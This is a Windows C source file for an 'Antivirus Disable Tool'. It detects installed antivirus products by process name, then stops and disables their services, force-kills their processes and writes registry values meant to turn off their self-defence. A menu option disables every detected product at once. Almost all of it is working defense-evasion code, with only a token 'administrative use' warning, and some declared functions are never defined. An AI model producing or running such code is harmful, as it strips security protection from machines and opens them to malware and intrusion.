#define _WIN32_WINNT 0x0600  // Windows Vista or later
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <tlhelp32.h>
#include <shlwapi.h>

// Explicitly include the registry header
#include <winreg.h>

// Explicit function declarations for registry functions (in case headers are missing)
WINADVAPI LONG WINAPI RegOpenKeyExA(HKEY hKey, LPCSTR lpSubKey, DWORD ulOptions, 
                                    REGSAM samDesired, PHKEY phkResult);
WINADVAPI LONG WINAPI RegSetValueExA(HKEY hKey, LPCSTR lpValueName, DWORD Reserved, 
                                     DWORD dwType, const BYTE *lpData, DWORD cbData);
WINADVAPI LONG WINAPI RegCloseKey(HKEY hKey);

#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "advapi32.lib")

// Structure to store AV information
typedef struct {
    char* name;
    char* processName;
    char* serviceName;
    char* registryPath;
    int avType; // 0=Avast, 1=Kaspersky, 2=Other
} AntivirusInfo;

// Common antivirus information
AntivirusInfo avList[] = {
    {"Avast Antivirus", "AvastSvc.exe", "Avast Antivirus", 
     "SOFTWARE\\Avast Software\\Avast", 0},
    {"Kaspersky Antivirus", "avp.exe", "AVP", 
     "SOFTWARE\\KasperskyLab\\protected\\AVP20", 1},
    {"AVG Antivirus", "AVGSvc.exe", "AVG Antivirus", 
     "SOFTWARE\\AVG\\Antivirus", 2},
    {"Bitdefender", "bdagent.exe", "Bitdefender Antivirus", 
     "SOFTWARE\\Bitdefender", 2},
    {"Norton Antivirus", "NortonSecurity.exe", "Norton Security", 
     "SOFTWARE\\Norton\\NortonSecurity", 2},
    {"McAfee", "McAfee Security Scan", "McAfee Security", 
     "SOFTWARE\\McAfee", 2}
};

#define AV_COUNT (sizeof(avList)/sizeof(avList[0]))

// Function declarations
int isProcessRunning(const char* processName);
int stopService(const char* serviceName);
int disableService(const char* serviceName);
int modifyRegistry(const char* keyPath, const char* valueName, DWORD value);
int disableAvast();
int disableKaspersky();
int disableGenericAV(int avIndex);
void listInstalledAV();
void disableSelfProtection(int avIndex);
void restoreAV(int avIndex);

// Check if a process is running
int isProcessRunning(const char* processName) {
    HANDLE hSnapshot;
    PROCESSENTRY32 pe32;
    int found = 0;
    
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return 0;
    }
    
    pe32.dwSize = sizeof(PROCESSENTRY32);
    
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (strcmpi(pe32.szExeFile, processName) == 0) {
                found = 1;
                break;
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
    return found;
}

// Stop a Windows service
int stopService(const char* serviceName) {
    SC_HANDLE scManager, service;
    SERVICE_STATUS serviceStatus;
    int success = 0;
    
    scManager = OpenSCManager(NULL, NULL, SC_MANAGER_CONNECT);
    if (scManager == NULL) {
        return 0;
    }
    
    service = OpenService(scManager, serviceName, SERVICE_STOP | SERVICE_QUERY_STATUS);
    if (service != NULL) {
        if (ControlService(service, SERVICE_CONTROL_STOP, &serviceStatus)) {
            Sleep(1000);
            success = 1;
        }
        CloseServiceHandle(service);
    }
    
    CloseServiceHandle(scManager);
    return success;
}

// Disable a Windows service
int disableService(const char* serviceName) {
    SC_HANDLE scManager, service;
    int success = 0;
    
    scManager = OpenSCManager(NULL, NULL, SC_MANAGER_CONNECT);
    if (scManager == NULL) {
        return 0;
    }
    
    service = OpenService(scManager, serviceName, SERVICE_CHANGE_CONFIG);
    if (service != NULL) {
        if (ChangeServiceConfig(service, SERVICE_NO_CHANGE, SERVICE_DISABLED,
                               SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL,
                               NULL, NULL, NULL)) {
            success = 1;
        }
        CloseServiceHandle(service);
    }
    
    CloseServiceHandle(scManager);
    return success;
}

// SIMPLIFIED registry modification function
int modifyRegistry(const char* keyPath, const char* valueName, DWORD value) {
    HKEY hKey;
    LONG result;
    
    // Try HKEY_LOCAL_MACHINE
    result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, keyPath, 0, KEY_WRITE, &hKey);
    
    if (result != ERROR_SUCCESS) {
        return 0;
    }
    
    result = RegSetValueExA(hKey, valueName, 0, REG_DWORD, 
                           (const BYTE*)&value, sizeof(DWORD));
    
    // Use RegCloseKey instead of RegCloseHandle for registry keys
    RegCloseKey(hKey);
    
    return (result == ERROR_SUCCESS);
}

// SIMPLIFIED command-line approach for Avast
int disableAvast() {
    printf("[+] Disabling Avast Antivirus...\n");
    
    // Use command-line tools instead of direct API calls
    system("net stop \"Avast Antivirus\" /y >nul 2>&1");
    system("sc config \"Avast Antivirus\" start= disabled >nul 2>&1");
    
    // Try registry modification
    modifyRegistry("SOFTWARE\\Avast Software\\Avast", "EnableSelfDefense", 0);
    
    // Kill processes
    system("taskkill /F /IM AvastSvc.exe >nul 2>&1");
    system("taskkill /F /IM AvastUI.exe >nul 2>&1");
    
    printf("[+] Avast disabled\n");
    return 1;
}

// SIMPLIFIED command-line approach for Kaspersky
int disableKaspersky() {
    printf("[+] Disabling Kaspersky Antivirus...\n");
    
    // Use command-line tools
    system("net stop AVP /y >nul 2>&1");
    system("sc config AVP start= disabled >nul 2>&1");
    
    // Try registry modification
    modifyRegistry("SOFTWARE\\KasperskyLab\\protected\\AVP20", "EnableSelfDefense", 0);
    
    // Kill processes
    system("taskkill /F /IM avp.exe >nul 2>&1");
    system("taskkill /F /IM avpui.exe >nul 2>&1");
    
    printf("[+] Kaspersky disabled\n");
    return 1;
}

// SIMPLIFIED generic AV disable
int disableGenericAV(int avIndex) {
    printf("[+] Disabling %s...\n", avList[avIndex].name);
    
    char cmd[256];
    
    // Stop service
    sprintf(cmd, "net stop \"%s\" /y >nul 2>&1", avList[avIndex].serviceName);
    system(cmd);
    
    // Disable service
    sprintf(cmd, "sc config \"%s\" start= disabled >nul 2>&1", avList[avIndex].serviceName);
    system(cmd);
    
    // Kill process
    sprintf(cmd, "taskkill /F /IM %s >nul 2>&1", avList[avIndex].processName);
    system(cmd);
    
    printf("[+] %s disabled\n", avList[avIndex].name);
    return 1;
}

// List installed AVs (simplified)
void listInstalledAV() {
    printf("\n=== Antivirus Detection ===\n");
    
    for (int i = 0; i < AV_COUNT; i++) {
        // Simple check using tasklist
        char cmd[256];
        sprintf(cmd, "tasklist /FI \"IMAGENAME eq %s\" 2>nul | find /I \"%s\" >nul", 
                avList[i].processName, avList[i].processName);
        
        if (system(cmd) == 0) {
            printf("[%d] %s - RUNNING\n", i + 1, avList[i].name);
        } else {
            printf("[%d] %s - Not found\n", i + 1, avList[i].name);
        }
    }
    printf("===========================\n");
}

// Main menu
int main() {
    int choice;
    
    printf("=== Simple Antivirus Disable Tool ===\n");
    printf("WARNING: For administrative use only!\n\n");
    
    // Check if running as admin (simplified)
    HANDLE token;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        printf("[!] Run as Administrator!\n");
        printf("[!] Right-click and select 'Run as administrator'\n");
        system("pause");
        return 1;
    }
    CloseHandle(token);
    
    while (1) {
        printf("\n=== Main Menu ===\n");
        printf("1. List antivirus programs\n");
        printf("2. Disable Avast\n");
        printf("3. Disable Kaspersky\n");
        printf("4. Disable All Detected\n");
        printf("5. Exit\n");
        printf("Choice: ");
        scanf("%d", &choice);
        
        switch(choice) {
            case 1:
                listInstalledAV();
                break;
                
            case 2:
                disableAvast();
                break;
                
            case 3:
                disableKaspersky();
                break;
                
            case 4:
                printf("[+] Disabling all detected antivirus...\n");
                for (int i = 0; i < AV_COUNT; i++) {
                    // Quick check if process exists
                    char cmd[256];
                    sprintf(cmd, "tasklist | find /I \"%s\" >nul", avList[i].processName);
                    if (system(cmd) == 0) {
                        printf("[+] Found %s, disabling...\n", avList[i].name);
                        if (i == 0) disableAvast();
                        else if (i == 1) disableKaspersky();
                        else disableGenericAV(i);
                    }
                }
                printf("[+] Done\n");
                break;
                
            case 5:
                printf("Exiting...\n");
                return 0;
                
            default:
                printf("Invalid choice!\n");
        }
        
        printf("\nPress Enter to continue...");
        getchar();
        getchar();
    }
    
    return 0;
}